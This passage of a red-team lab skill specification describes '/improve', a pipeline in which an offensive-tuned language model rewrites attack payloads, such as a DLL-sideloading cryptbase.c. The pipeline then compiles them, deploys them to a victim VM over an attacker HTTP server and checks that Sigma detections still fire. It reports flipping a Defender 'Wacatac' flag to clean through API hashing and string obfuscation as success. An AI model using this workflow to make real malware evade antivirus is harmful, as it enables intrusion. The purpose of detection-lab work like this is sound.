mv -f "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}.tmp.improve" \
      "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}"
chmod --reference="${SNAPSHOT}/lab/payloads/${RELPATH}" \
      "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}"
```

### Exit Criteria For This Phase

- Improved file exists at `${CAMPAIGN_DIR}/lab/payloads/${RELPATH}` (replaces the original in the campaign tree)
- No `<thinking>` / `<|channel>` markers in the destination file
- In chunked mode: every chunk produced non-empty sanitised output, and the splice plan is recorded in `improve_state.json`

---

## PHASE 3 — VALIDATE

Cheap, fast, file-format-only checks. Catch obvious model garbage before paying for a victim round-trip.

| File extension | Validation |
|----------------|------------|
| `.c`, `.cpp`   | Cross-compile on attacker with the same flags `lab/README.md` documents (or, if not documented, the simulate skill's defaults: `x86_64-w64-mingw32-gcc <file> -o <file>.test.exe -mwindows -lwininet -lws2_32 -s`). On compile failure, capture the gcc errors. |
| `.ps1`         | Parse on victim with `[System.Management.Automation.Language.Parser]::ParseFile()` — no execution, just AST validity. |
| `.cmd`, `.bat` | Lightweight: parse on victim with `cmd /c if exist <file> echo OK` → that just confirms readability, but at least catches BOM / encoding issues. |
| `.py`          | `python3 -m py_compile <file>` on attacker. |
| `.vbs`, `.js`  | `cscript //nologo //X <file>` … no, that runs it. Just check it parses with a quick `wscript //E:VBScript //Job:noop` shim. Or skip and rely on Phase 4 catching it. |

If validation fails:
- **First validation failure of the run**: classify as a small fix, attempt a one-shot inline patch (see Phase 5.1) before kicking another improve cycle.
- **Repeated validation failures**: back to Phase 2 with a refined prompt: `"The previous output failed to compile with the following error: <error>. Fix the build error while keeping the rest of the improvement intact."`

### Exit Criteria
- File parses / builds cleanly OR a small-fix patch was applied that did
- Build artifacts (the `.test.exe` etc.) are kept around for Phase 4

---

## PHASE 4 — TEST (deploy + run on victim)

Goal: prove the improved payload still works end-to-end the way `lab/README.md` documents, AND still emits the detection signals the campaign's Sigma rules look for.

### 4.1 Stage The Improved File On victim

Reuse the lab's existing attacker HTTP server pattern:

```bash
# Start attacker file server (same one /verify uses)
lab_ssh attacker "rm -rf /tmp/improve-test && mkdir -p /tmp/improve-test && \
    pkill -f 'http.server 8001' 2>/dev/null"
tar -C "${CAMPAIGN_DIR}/lab/payloads" -cf - . \
  | lab_ssh_raw attacker "tar -C /tmp/improve-test -xf -"
lab_ssh attacker "cd /tmp/improve-test && nohup setsid python3 -m http.server 8001 \
    </dev/null >/tmp/improve-http.log 2>&1 & disown"

# Pull on victim
lab_ssh victim "if (Test-Path C:\\Users\\Public\\improve-test) { \
    Remove-Item -Recurse -Force C:\\Users\\Public\\improve-test }; \
    New-Item -ItemType Directory C:\\Users\\Public\\improve-test | Out-Null; \
    (New-Object System.Net.WebClient).DownloadFile( \
        'http://${ATTACKER_IP}:8001/${RELPATH}', \
        'C:\\Users\\Public\\improve-test\\${FILE_BASENAME}')"
```

The improved payload runs from `C:\Users\Public\improve-test\` rather than `C:\Users\Public\lab\` — keeps the test environment isolated from any leftover `/simulate` state.

### 4.2 Execute

The execution command is taken from `lab/README.md`'s reproduction walkthrough — find the step that invokes this exact filename and use that exact invocation.

```bash
# Heuristic: grep README for the file basename inside a powershell / bash code block
INVOCATION=$(awk -v f="$FILE_BASENAME" '
    /^### / { in_step=1 }
    /^```(powershell|bash|cmd)/ { in_block=1; next }
    /^```/ { in_block=0; next }
    in_block && $0 ~ f { print; exit }
' "${CAMPAIGN_DIR}/lab/README.md")
```

If no match is found, the operator must supply the invocation explicitly. Run via the appropriate shell on victim, capture stdout + stderr + exit code, time-box the call (default 60 s).

### 4.3 Compare Against Expected Output

Same fuzzy-matcher rules `/verify` uses (PIDs stripped, timestamps stripped, `...` wildcards). The expected output comes from the same README code block.

### 4.4 Verify The Detection Signal Still Fires

For each Sigma rule under `lab/detection/sigma/`, extract its key registry / process / file artefact and confirm the artefact exists post-execution on victim:

| Rule artefact                            | Verification command on victim |
|------------------------------------------|-------------------------------|
| Registry value (Sysmon Event 13 target)  | `Get-ItemProperty <key> -Name <value>` returns expected data |
| Service registration                     | `Get-Service <name>` returns the expected ServiceType/StartType |
| File drop                                | `Test-Path <path>` returns True; size matches |
| Process termination (Event 5 target)     | (cannot verify post-hoc without Sysmon — skip with a note) |

If the improved payload no longer produces any one of the detection-relevant artefacts, that's a hard failure — the improvement broke the *point* of the lab.

### 4.5 Cleanup (mandatory)

Run the campaign's cleanup script (or the inline cleanup from `lab/README.md`'s last step). Confirm victim is back to pre-test state. Remove the `improve-test` staging dir.

```bash
lab_ssh victim "Remove-Item -Recurse -Force \
    C:\\Users\\Public\\improve-test -ErrorAction SilentlyContinue"
lab_ssh attacker "pkill -f 'http.server 8001' 2>/dev/null"
```

### Exit Criteria

- Improved payload executed; output captured
- Output compared against README's expected lines: PASS / PARTIAL / FAIL
- Detection-signal artefacts: present / missing list captured
- victim is clean; attacker HTTP server stopped

---

## PHASE 5 — TRIAGE LOOP

Decide what happens next based on Phase 3 + Phase 4 results:

### 5.1 Small-Fix Path

Triggered when:
- Compile fails on a single line with a clear cause (typo, missing semicolon, missing import)
- PowerShell parse fails with a single syntax error
- Runtime output is one line off from expected (extra warning, etc.)

The skill attempts an in-place patch using its own knowledge (NOT another improve.py round-trip), then re-runs Phase 3 + Phase 4. Record the patch in `improve_state.json` → `cycles[N].small_fixes`. Counts as part of the same cycle, not a new one.

If the in-place patch itself fails or the next test still fails, demote to the large-fix path.

### 5.2 Large-Fix Path

Triggered when:
- Multiple compile / runtime errors
- The behavioural output diverged in non-trivial ways (different process tree, missing a registry write, payload terminated early)
- Detection-signal artefact is missing

Compose a refined prompt that includes:
- The exact failure (compile error text, mismatched output, missing artefact path)
- The instruction "Fix the failure while keeping every other improvement from the previous cycle intact"
- The unchanged guard-rail preamble from Phase 1.2

Increment the cycle counter and go back to Phase 2.

### 5.3 Cycle Cap

If `cycle == max_cycles` and Phase 4 still doesn't pass:
- The current on-disk file is whatever cycle N produced
- Restore from the snapshot is offered to the operator (`cp -a "${SNAPSHOT}/lab/payloads/${RELPATH}" "${CAMPAIGN_DIR}/lab/payloads/${RELPATH}"`) but not auto-executed
- The skill aborts with the verdict `CYCLES_EXHAUSTED` and the chain of prompts + failures in `improve.md`

### 5.4 Success Path

Phase 4 is PASS, detection signals all fire, cleanup confirmed clean → **proceed to Phase 6 (PROPAGATE).** Phase 6 will decide whether to apply sympathetic edits to the rest of the campaign tree based on what observably changed between the snapshot and the new payload; Phase 7 (REPORT) always runs after that, regardless of Phase 6's decision.

### Exit Criteria

- Phase 4 PASS → continue to **Phase 6** (which will gate on the Phase 5 verdict — `IMPROVED` or `IMPROVED + DRIFT` runs, everything else skips — and then flow to Phase 7)
- OR cycle cap hit → continue to **Phase 6** with verdict `CYCLES_EXHAUSTED` (Phase 6 will self-skip on that verdict, straight to Phase 7)
- OR validation impossible (e.g. file isn't compilable on this lab, no clear test step in README) → continue to **Phase 6** with verdict `INCONCLUSIVE` (Phase 6 self-skips; Phase 7 records the reason)

---

## PHASE 6 — PROPAGATE

After a successful improve cycle, downstream documentation and build scaffolding go out of sync with the payload. If `cryptbase.c` grew from 159 → 375 lines (v2 → v3 of the 2026-04-15 cpuz campaign), the README still documents the old artefact size, `build_and_stage.sh` still uses the pre-improve compile line, and `improvement_candidates.json` still lists the file as HIGH priority. Phase 6 closes that gap mechanically — it makes deterministic, rule-based edits to a fixed allowlist of files. No model calls, no prose rewrites, no touching of detection rules.

### 6.0 Gate — Should Phase 6 Run?

Phase 6 runs only when the verdict from Phase 5 is `IMPROVED` or `IMPROVED + DRIFT`. Record `phase_6.status = skipped` with the reason for every other verdict:

| Phase 5 verdict         | Phase 6 action |
|-------------------------|----------------|
| `IMPROVED`              | Run |
| `IMPROVED + DRIFT`      | Run (drift is noted in the propagated README) |
| `IMPROVED + UNTESTED`   | Skip — an untested improvement should not rewrite docs that say "the chain works end-to-end" |
| `CYCLES_EXHAUSTED`      | Skip — the on-disk file isn't a known-good state |
| `FAILED + ROLLED_BACK`  | Skip — nothing to propagate |
| Operator passed `--no-propagate` | Skip — record the flag |

Also skip if Phase 6.1 detects zero observable-fact changes (see below).

### 6.1 Detect Observable-Fact Changes

Compare the pre-improve snapshot (`${SNAPSHOT}/lab/payloads/${RELPATH}`) against the post-improve file (`${CAMPAIGN_DIR}/lab/payloads/${RELPATH}`) along a fixed set of dimensions. Each dimension produces zero or more "facts" that may need to propagate:

#### 6.1.a Binary artefact sizes (C/C++/C#/Rust)

Rebuild the payload on attacker using the exact command in `lab/payloads/scripts/build_and_stage.sh` (as it stands right now — propagation may edit the script in 6.2, but at 6.1 it is still the pre-propagate version). Record:

```json
{
  "artefact": "CRYPTBASE.dll",
  "pre_bytes":  14848,                     // size before the improve cycle (from snapshot-built DLL)
  "post_bytes": 17920,                     // size after the improve cycle (from current-built DLL)
  "pre_sha256": "...",
  "post_sha256": "...",
  "path_in_readme": "evidence/build/CRYPTBASE.dll"
}
```

If the pre-improve binary cannot be rebuilt (the snapshot's source might need flags the current script no longer has), fall back to reading the README's documented sizes and treat that as the "pre" number.

#### 6.1.b Import Address Table delta

For PE sources, run `x86_64-w64-mingw32-objdump -p <post>.dll | grep 'DLL Name'` on pre and post. Record added / removed DLL-Name imports:

```json
{
  "iat_delta": {
    "removed": ["WININET.dll", "amsi.dll"],
    "added":   []
  }
}
```

This is the signal that drives build-script updates — a removed `WININET.dll` import means the build script should drop `-lwininet`. An added `.dll` import might mean a new `-l<lib>` flag is required.

#### 6.1.c New companion files in `lab/payloads/windows/` (or equivalent)

List every file that exists in the post-improve tree but not in the snapshot (filter to text sources: `*.c`, `*.cpp`, `*.cs`, `*.rs`, `*.ps1`, `*.py`, `*.rc`, `*.def`, `*.asm`). For each: record the filename and a one-line synopsis from the file's header comment (if any).

The classic case is `version.rc` — added by the operator to ship a VERSIONINFO resource. The build script needs a new `windres` step to compile it.

#### 6.1.d TTP-comment delta

Grep the post source for lines matching `T\d{4}(\.\d{3})?` in comments. Compare against the snapshot's TTP set:

```json
{
  "ttps_added": ["T1027"],        // now-present, previously-absent
  "ttps_removed": []              // previously-present, now-absent (rare)
}
```

Added TTPs propagate into `metadata.json` tags and `ttp_analysis.md`.

#### 6.1.e Plaintext-string delta

For C/C++ sources, run `strings <post>.dll | sort -u` vs the same on the pre-build. Only record strings that match a small "distinctive" pattern set (campaign hostname, marker substrings, AMSI / WinINet API names) — not every `.rodata` churn. The purpose is to detect obfuscation: if `amsi.dll` used to appear as a plaintext string and no longer does, that's a propagateable fact.

#### 6.1.f Compile-time requirement delta

Parse the post source for:
- `#include` directives that weren't in the snapshot → implies new libraries
- `#include <wininet.h>` removed → implies `-lwininet` no longer needed
- Use of `__readgsqword`, PEB walker structures → implies API hashing (informational, not a build-script change)
- Existence of a sibling `.rc` file and an `#include <winver.h>` or `VERSIONINFO` keyword → implies `windres` step

#### 6.1.g Test-phase AV verdict delta

Read the Phase 4 test result. If Phase 4 previously recorded the payload as AV-flagged (hard-flag, via `improvement_candidates.json` → `av.hard_flag: true` or Phase 4's captured Defender events) and the current Phase 4 run recorded zero AV events, record:

```json
{
  "av_verdict_flip": {
    "from": "hard-flag (Trojan:Win32/Wacatac.B!ml)",
    "to":   "clean (no Defender events in window)"
  }
}
```

This drives the README's Generated-Payloads-table emoji flip and the Executive-Summary blurb.

### 6.2 Build the Propagation Plan

For each file in the allowlist, compute the specific edits that the facts from 6.1 imply. Each edit is a `(file, mode, anchor, old_fragment, new_fragment, rationale)` tuple. No file gets a wholesale rewrite — every edit is an *anchored* substitution on a narrow region.

#### 6.2.a `lab/payloads/scripts/build_and_stage.sh`

Allowed edits:

| Trigger (fact from 6.1) | Edit |
|-------------------------|------|
| IAT removed `WININET.dll` | Strip `-lwininet` from the gcc line compiling the matching source |
| IAT removed `CRYPT32.dll` / `ADVAPI32.dll` / similar | Strip the matching `-lX` flag |
| IAT added `<newlib>.dll` | Add `-l<newlib>` to the gcc line |
| New companion file `version.rc` present | Before the gcc line for the matching source: insert `x86_64-w64-mingw32-windres "${HERE}/windows/version.rc" -O coff -o "${OUT}/version.o"`. Then add `"${OUT}/version.o"` as an object argument to the gcc line. |
| New companion `.rc` with a different name | Same pattern with the new filename |
| New companion `.c` that needs to be linked into the same DLL | Not auto-propagated — flag as MANUAL (a new translation unit is non-trivial to splice) |

The script is written in bash, so edits use a small AST-free heuristic: find the `gcc` / `clang` invocation whose `-o` target matches the payload's compiled name, and rewrite its argument list. If multiple such lines exist or the parse is ambiguous, flag MANUAL rather than guessing.

#### 6.2.b `lab/README.md`

Allowed edits, all anchored on specific sentinels. If any sentinel is missing (the operator has rewritten that section of the README by hand), flag the edit as MANUAL and move on — do not blindly regex across the file.

| Trigger | Anchor | Edit |
|---------|--------|------|
| Binary size change (6.1.a) | The fenced code block under `### Step 1` that contains `# Output:` and lists the four artefact sizes | Replace each `(<N> B)` with the current byte count. Preserve the surrounding formatting verbatim. |
| Binary size change affects ZIP size too | Same block, the `cpu-z_2.19-en.zip` (or equivalent name) line | Same byte replacement. |
| AV verdict flip (6.1.g) | The row in the "Generated Payloads — Fidelity Analysis" table whose first column matches the improved file's `payloads/.../<basename>` path | Update the "AV verdict" emoji + text (e.g. 🔴 hard-flag (...) → 🟢 clean (reason in parens)) and flip the "Priority for `/improve`" to `none` |
| AV verdict flip (6.1.g) | The **Fidelity Scorecard** block's `Default-Defender AV verdict:` line, if present | Update the verdict text |
| New TTPs (6.1.d) | The Fidelity Scorecard's technique-row block (the multi-line ASCII table with `T1xxx Pri Exec Net ...`) | Insert a row for each new TTP. Priority = P1 by default; all-category-20 row (100%) unless Phase 4 measured otherwise |
| New companion `version.rc` → VERSIONINFO | The "Deviations from Threat Intel" table's "host EXE signed" row, if present | Append a short suffix noting that the VERSIONINFO on the DLL closes part of the gap |

#### Reproduction Walkthrough edits (anchored on `### Step N` headings and fenced code blocks):

| Trigger | Anchor | Edit |
|---------|--------|------|
| Binary SHA256 change (6.1.a) | Prose line containing `sha256` or `sha-256` (case-insensitive) within a `### Step` section | Replace the old hash literal with the new one |
| Binary size change (6.1.a) | Prose mentioning the old byte count (e.g. `48,640 bytes` or `48640 bytes`) within a `### Step` section | Replace with the new byte count |
| Script removed or renamed | Fenced code block referencing the old script name (e.g. `queue_tasks.sh`) | Replace the code block content with the equivalent inline commands (e.g. direct `curl` calls to the C2 API). If the replacement is non-trivial, flag as MANUAL. |
| Breadcrumb / log file removed by improve | Evidence Index table row referencing the removed file | Update the description to note the file is historical (from the original `/simulate` run) rather than deleting the row |
| New companion file added (6.1.c) | The transfer step (`### Step 3` or equivalent) that lists files to transfer | Append the new filename to the transfer list |

Anything else — IOC comparison table, detection-rule descriptions — is NOT touched by the skill. If the operator rewrites a prose section and wants propagation to respect a different anchor, they update the anchor sentinels in the README and re-run.

#### 6.2.c `lab/ttp_analysis.md`

Allowed edits:

| Trigger | Anchor | Edit |
|---------|--------|------|
| New TTP (6.1.d) | The first row of the TTP matrix table (detected by column headers `TTP ID` + `Technique` + `Tactic`) | Insert a new row at the end of the table body with the new TTP ID + a rule-derived row (Tactic from a small lookup map, Platform = `victim` for Windows-side TTPs, Fidelity/Priority = `High / P1` default). |
| AV verdict flip (6.1.g) | The "Fidelity Caveats" section (detected by `^## Fidelity Caveats`) | Append one bullet noting the bypass mechanism and which Defender signature was flipped. |

#### 6.2.d `metadata.json`

Allowed edits:

| Trigger | Edit |
|---------|------|
| New TTP (6.1.d) | Append each new TTP ID to `tags` (dedup preserved; order: existing tags, then new ones). |
| AV verdict flip where the *signature family* is named in the Phase 4 output | Append a kebab-case tag of the signature family (e.g. `wacatac-bypass`). Lower-case, strip punctuation. |
| API hashing / PEB walking / XOR strings detected (6.1.f) | Append `api-hashing`, `peb-walking`, `string-obfuscation` as appropriate |

`manually_verified` is never touched. The JSON is re-parsed after the edit; if parsing fails the edit is rolled back from the snapshot and recorded as MANUAL.

#### 6.2.e `lab/improvement_candidates.json`

Allowed edits:

| Trigger | Edit |
|---------|------|
| The improved file's entry exists | Set `priority: "none"`, add `resolved_at: <ISO-8601 UTC>`, `resolved_by: "/improve cycle <N>"`, replace the `reasons[]` array with a single entry describing the applied transformations (pulled from Phase 5's cycle summary). Preserve every other field. |
| The improved file's entry does not exist | Skip — the file may have been added outside the `/simulate` → `/improve` flow. Do not fabricate an entry. |
| Any `av.hard_flag: true` / `av.soft_flag: true` flags on the entry | Flip to `false`; record the previous value in a `previously_flagged_as` field for the audit trail. |

### 6.3 Operator Approval

Print the full propagation plan as a per-file unified diff. Example for the 2026-04-15 cpuz case:

```
Phase 6 — propagation plan for cryptbase.c improvements
─────────────────────────────────────────────────────────
  [1] lab/payloads/scripts/build_and_stage.sh              2 hunks
      + windres version.rc step
      - -lwininet flag
  [2] lab/README.md                                        4 hunks
      ~ Step 1 expected sizes (14848 → 17920, 12427 → 13891)
      ~ Generated-Payloads row for cryptbase.c (🔴 → 🟢)
      ~ Fidelity scorecard: add T1027 row (P1, 100%)
      ~ Executive summary: append Wacatac-bypass note
  [3] lab/ttp_analysis.md                                  2 hunks
      + T1027 matrix row
      + Fidelity-caveats bullet
  [4] metadata.json                                        1 hunk
      + tags: api-hashing, peb-walking, wacatac-bypass, T1027
  [5] lab/improvement_candidates.json                      1 hunk
      ~ cryptbase.c: priority high → none; av flags false

Apply all? [Y]es / [n]o / [s]elect individual / [d]iff                         :
```

- `Y` — apply every edit. Default.
- `n` — skip Phase 6 entirely. Each planned edit is recorded in the report as `deferred (operator declined)`.
- `s` — per-edit prompt. Each gets `y`/`n`, approved ones applied.
- `d` — print the full unified diff of every hunk, then re-prompt.

If `--auto-propagate` was passed, act as if the operator said `Y` without prompting. Still print the summary, just don't block. If both `--auto-propagate` and `--no-propagate` are set, `--no-propagate` wins.

### 6.4 Apply the Approved Edits Atomically

For each approved edit:

1. Write the new file content to `${file}.tmp.propagate` in the same directory.
2. For JSON files: re-parse the temp file with `json.load()`. On failure, delete the temp and mark the edit MANUAL (with the parse error in the audit). Do NOT proceed to the rename.
3. For YAML files (none in the current allowlist, but defensive): same pattern with `yaml.safe_load()`.
4. For shell scripts: run `bash -n ${file}.tmp.propagate`. On syntax-check failure, delete the temp and mark MANUAL.
5. For markdown: no parse check — just byte-length sanity (reject if new length is <50% or >300% of the old length, which would suggest a regex ran wild).
6. `os.replace(tmp, final)` — atomic on the same filesystem.
7. `chmod --reference="${SNAPSHOT}/${relpath}" "${file}"` — preserve the original mode bits.

After every edit, re-validate the affected file a second time with a read-back check (parse the two JSON files again after writing). If any re-read fails, restore that single file from `${SNAPSHOT}/${relpath}` and mark MANUAL.

### 6.5 Record Every Propagation

In `improve_state.json`, under `cycles[N].propagations`, record per edit:

```json
{
  "file":   "lab/payloads/scripts/build_and_stage.sh",
  "hunks":  [{"line_before": 11, "line_after": 15, "mode": "replace", "rationale": "iat_delta.removed: WININET.dll"}],
  "status": "applied | deferred | manual | parse_failed",
  "note":   "" // populated on deferred/manual/parse_failed
}
```

The improve.md report (Phase 7) surfaces these in a dedicated "Phase 6 — Propagation" section.

### Exit Criteria

- Every planned edit is in exactly one of: `applied`, `deferred`, `manual`, `parse_failed`
- All `applied` files parse (JSON / YAML) or lint (bash) or pass byte-length sanity (markdown)
- The Phase 0 snapshot is still intact — Phase 6 never writes into `${SNAPSHOT}`
- No file outside the Phase 6 allowlist has been touched
- The console summary names every affected file and whether it was applied or not

---

## PHASE 7 — REPORT

### 7.1 Verdict

| Outcome | Verdict |
|---------|---------|
| Phase 4 PASS, all detection signals fire, cleanup clean | **IMPROVED** |
| PASS but with one or more PARTIAL detection signals | **IMPROVED + DRIFT** |
| Cycle cap hit, file replaced but tests still failing | **CYCLES_EXHAUSTED** |
| Improve engine returned junk / never produced a valid output | **FAILED + ROLLED_BACK** (snapshot restored) |
| Operator passed `--no-test` and Phase 4 was skipped | **IMPROVED + UNTESTED** |

### 7.2 Write `lab/improve.md`

```markdown
# Improve Report — <campaign slug>

**Run at:** YYYY-MM-DD HH:MM:SS UTC
**Operator:** <user>@<host>
**Target:** `lab/payloads/<relpath>`
**Verdict:** **IMPROVED | IMPROVED + DRIFT | CYCLES_EXHAUSTED | FAILED + ROLLED_BACK | IMPROVED + UNTESTED**

## Cycles

### Cycle 1
- **Prompt:** <the operator's prompt + composed guard-rail (truncated to ~500 chars)>
- **Input file:** `<bytes / sha256[:12]>`
- **Output file:** `<bytes / sha256[:12]>` — **diff: +N / -M lines**
- **Validation:** PASS | FAIL: `<error excerpt>`
- **Test:** PASS | PARTIAL | FAIL: `<output excerpt>`
- **Detection signals:** registry ✓ / service ✓ / file ✓
- **Small fixes applied:** none | `<one-line description of each fix>`

(... one block per cycle ...)

## Final State

- **File written:** `lab/payloads/<relpath>` (sha256 `<hash>`, <bytes> bytes)
- **Lines vs original:** +N / -M / Δ N
- **Build artefact (if applicable):** `<temp build path on attacker>` — sha256 `<hash>`

## Detection Coverage

| Rule | Artefact | Status after improve |
|------|----------|---------------------|
| `byovd_nseckrnl_device_open.yml`   | `\\.\NSecKrnl` open | ✓ unchanged |
| `byovd_driver_drop_programdata.yml` | `C:\ProgramData\402.sys` write | ✓ unchanged |
| ...                                | ... | ... |

If any rule shows ✗ post-improve, the improvement broke the lab's purpose — recommend revert.

## Diff Summary

(unified diff of the original snapshot version vs. the final improved version, truncated to ~200 lines)

## Phase 6 — Propagation

(Only present if Phase 6 ran. Otherwise a one-liner: `Phase 6 — skipped (<reason>)`.)

Status: **<N applied / M deferred / K manual / P parse_failed>**

| File | Status | Hunks | Rationale |
|------|--------|------|-----------|
| `lab/payloads/scripts/build_and_stage.sh` | applied | 2 | iat_delta.removed: WININET.dll; new companion file: version.rc |
| `lab/README.md` | applied | 4 | size delta; av_verdict_flip; ttps_added: T1027 |
| `lab/ttp_analysis.md` | applied | 2 | ttps_added: T1027; av_verdict_flip |
| `metadata.json` | applied | 1 | ttps_added: T1027; av_verdict_flip |
| `lab/improvement_candidates.json` | applied | 1 | resolved (priority high -> none) |

Flagged as MANUAL (operator follow-up):
- (file) — (reason; e.g. "new translation unit detected, non-trivial splice not attempted")

## Snapshot Location

```
content/campaigns/.improve-backups/<slug>-<file>-<ts>/
```

Restore the single improved file:
```bash
cp -a content/campaigns/.improve-backups/<slug>-<file>-<ts>/lab/payloads/<relpath> \
       content/campaigns/<slug>/lab/payloads/<relpath>
```

Restore the entire campaign:
```bash
rm -rf content/campaigns/<slug>
cp -a  content/campaigns/.improve-backups/<slug>-<file>-<ts> \
       content/campaigns/<slug>
```

## Recommendation

- **IMPROVED** → done. If Phase 6 ran and applied every propagation, the README / build script / metadata are already aligned with the new payload — go straight to `/pipeline` or `/verify`. If any Phase 6 hunk was flagged MANUAL, hand-finish it before running `/pipeline`.
- **IMPROVED + DRIFT** → same as IMPROVED, but review the partial detection signals. If the drift is acceptable (rule still fires on the *new* artefact pattern with a small tweak), update the Sigma rule to match by hand (Phase 6 does not touch detection rules). If not, revert and try a more conservative prompt.
- **CYCLES_EXHAUSTED** → the on-disk file is the last cycle's attempt. Either restore from the snapshot and try a different prompt, or hand-finish the file using the model output in `improve.md` as a reference. Phase 6 did not run in this case.
- **FAILED + ROLLED_BACK** → the model never produced a usable output. Check the model is up on inference; check the prompt isn't asking for something the model can't do; consider chunking the file into smaller asks. Phase 6 did not run.
- **IMPROVED + UNTESTED** → operator skipped the test phase. Phase 6 did not run (propagating sizes / AV-verdict changes requires a test phase). Run `/verify` before publishing.
```

### 7.3 Write `lab/improve_state.json`

```json
{
  "version":  "1.0",
  "started":  "...",
  "finished": "...",
  "campaign": "<slug>",
  "operator": "<user>@<host>",
  "target":   "lab/payloads/<relpath>",
  "snapshot": "<absolute path>",
  "verdict":  "IMPROVED | IMPROVED + DRIFT | CYCLES_EXHAUSTED | FAILED + ROLLED_BACK | IMPROVED + UNTESTED",
  "max_cycles": 3,
  "cycles": [
    {
      "n":            1,
      "prompt_sha256": "<hash of composed prompt>",
      "input_sha256":  "<hash of input file>",
      "output_sha256": "<hash of output file>",
      "diff_lines":    { "added": N, "removed": M },
      "validation":    "PASS | FAIL",
      "validation_error": "<error excerpt or null>",
      "test":          "PASS | PARTIAL | FAIL | SKIPPED",
      "test_summary":  "<one-line>",
      "detection_signals": { "registry": "ok|missing", "service": "ok|missing", "file": "ok|missing" },
      "small_fixes":   [ "<one per fix>" ]
    }
  ],
  "final_sha256": "<hash of the file now on disk>"
}
```

### 7.4 Console Summary

```
═══════════════════════════════════════════════════════════════
  IMPROVE COMPLETE — <campaign slug>
═══════════════════════════════════════════════════════════════
  Verdict:        IMPROVED
  Target:         lab/payloads/<relpath>
  Cycles:         2 of 3
  Diff:           +124 lines / -47 lines
  Build:          PASS  (mingw cross-compile, 47104 bytes)
  Test:           PASS  (victim execution, all 4 expected lines matched)
  Detection:      ✓ registry, ✓ service, ✓ file
  Cleanup:        PASS  (victim clean)

  Snapshot:       content/campaigns/.improve-backups/
                  <slug>-<file>-<YYYYMMDD-HHMMSS>/
  Report:         lab/improve.md

  Recommendation: re-run /verify if README references the old payload
                  shape (e.g. function names, output strings); otherwise
                  proceed to /pipeline.

  Full revert:    cp -a <snapshot>/lab/payloads/<relpath>
                        <campaign>/lab/payloads/<relpath>
═══════════════════════════════════════════════════════════════
```

### Exit Criteria

- `improve.md` written
- `improve_state.json` finalized
- Console summary printed
- Snapshot is intact for revert

---

## INVOCATION PATTERNS

| Invocation                                                              | Behavior |
|-------------------------------------------------------------------------|----------|
| `/improve`                                                              | Most recent campaign, interactive file selection, default prompt |
| `/improve <slug>`                                                       | Specific campaign, interactive file selection |
| `/improve <slug> <relpath>`                                             | Specific file, default prompt. Phase 6 propagation runs interactively (operator approves the plan). |
| `/improve <slug> <relpath> "<prompt>"`                                  | Specific file + explicit prompt |
| `/improve <slug> <relpath> "<prompt>" --max-cycles 5`                   | Up to 5 cycles instead of 3 |
| `/improve <slug> <relpath> --no-test`                                   | Just regenerate + validate; skip victim round-trip. Phase 6 is also skipped in this mode (no test → no AV-verdict / size-from-fresh-build data to propagate). |
| `/improve <slug> <relpath> --no-propagate`                              | Skip Phase 6 entirely. Payload is rewritten as normal; docs / build script stay stale (operator's problem to close by hand). |
| `/improve <slug> <relpath> --auto-propagate`                            | Apply every Phase 6 edit without prompting. Still prints the plan for the audit trail. Recommended in `/pipeline`-like batch flows where interactivity is a blocker. |
| `/improve <slug> <relpath> --dry-run`                                   | Show composed prompt + file size + chunk plan, exit. Also prints a "Phase 6 would propagate to…" projection if the dry-run has enough signal (pre-build size from a clean snapshot build). |
| `/improve <slug> <relpath> --force`                                     | Proceed even if audit files newer than payload |
| `/improve <slug> <relpath> --chunked`                                   | Force chunked mode even on small files (e.g. for testing the decomposition) |
| `/improve <slug> <relpath> --whole-file`                                | Force whole-file mode, disable the auto-retry-in-chunked on collapse |
| `/improve <slug> <relpath> --chunk-threshold N`                         | Override the line threshold that triggers chunked mode (default 150 for C/C++/C#, 120 for PS1) |
| `/improve <slug> <relpath> --chunks '<spec>'`                           | Manual chunk plan: a JSON array of `{"id":"name", "lines":"start-end"}` entries. Skips automatic decomposition — useful when the language-specific decomposer doesn't detect boundaries cleanly. |
| `/improve <slug> all-high`                                              | Batch mode: iterate every `priority=high` file from `lab/improvement_candidates.json` sequentially. Each file gets its own snapshot + report. Operator is prompted before the next file so a single Ctrl-C stops the batch. Only allowed if `improvement_candidates.json` exists. |
| `/improve <slug> --ignore-candidates`                                   | Fall back to a plain directory listing even if `lab/improvement_candidates.json` exists. Useful when `/simulate`'s signal is stale (e.g. after a hand-edit). Recorded in `improve_state.json`. |

---

## ANTI-PATTERNS

- ❌ **Improving more than one file per invocation.** Batch runs hide which prompt produced which regression. One payload target, one prompt, one snapshot. (Phase 6 may touch *several* downstream docs/scaffolding files in a single run, but those are sympathetic edits to keep the campaign consistent — not additional improve targets.)
- ❌ **Sending `lab/detection/`, `lab/README.md`, `metadata.json`, or evidence files to the model.** Out of scope for the LLM step. The model is offensive-security-tuned; defensive content is the wrong target. Phase 6 may *rule-edit* the README / metadata / ttp_analysis / build script — those edits are deterministic and anchored, never model-driven.
- ❌ **Auto-rewriting IOC tables or Sigma / Suricata / Falco rules.** Phase 6 never touches detection rules (the detection contract is "the rule still fires because runtime behaviour is preserved"). If the improvement changed observable-behaviour artefacts (different file paths, different process tree, missing registry write), that's a detection-rule edit decision that stays with the operator. Phase 6 flags the inconsistency and stops there. Note: Phase 6 **does** update the Reproduction Walkthrough (SHA256 hashes, file sizes, script references, evidence index) — those are factual anchors, not prose narrative.
- ❌ **Asking the model to remove cleanup logic.** The cleanup contract is a hard guard-rail. The composed prompt explicitly forbids it.
- ❌ **Asking the model to weaponise impact ("encrypt every file on disk", "actually kill EDR").** Same — guard-railed in the preamble.
- ❌ **Skipping the snapshot.** Without the snapshot, a bad cycle is unrecoverable.
- ❌ **Skipping Phase 4 (the test) for "speed".** That's `--no-test`, which is allowed but the verdict is `IMPROVED + UNTESTED` — explicitly second-class.
- ❌ **Bypassing the cycle cap with prompt engineering ("just keep going until it works").** The cap is there to protect the operator's time. Hit it = stop and let a human decide.
- ❌ **Running on a campaign mid-pipeline without `--force`.** Improve invalidates verify/redact/push audit reports if the file changes; warn before proceeding.
- ❌ **Logging the model's full streamed output verbatim into git-tracked files.** The output goes into `improve_state.json` (gitignored). The audit `improve.md` summarises but does not embed the full model trace.
- ❌ **Forcing `--whole-file` on files past the decomposition threshold without a reason.** The BugTraceAI Apex G4 26B Q4 model reproducibly collapses on whole-file rewrites past ~200 lines regardless of prompt quality. If you override the default, document why in the run report (`operator_prompt` field in `improve_state.json`).
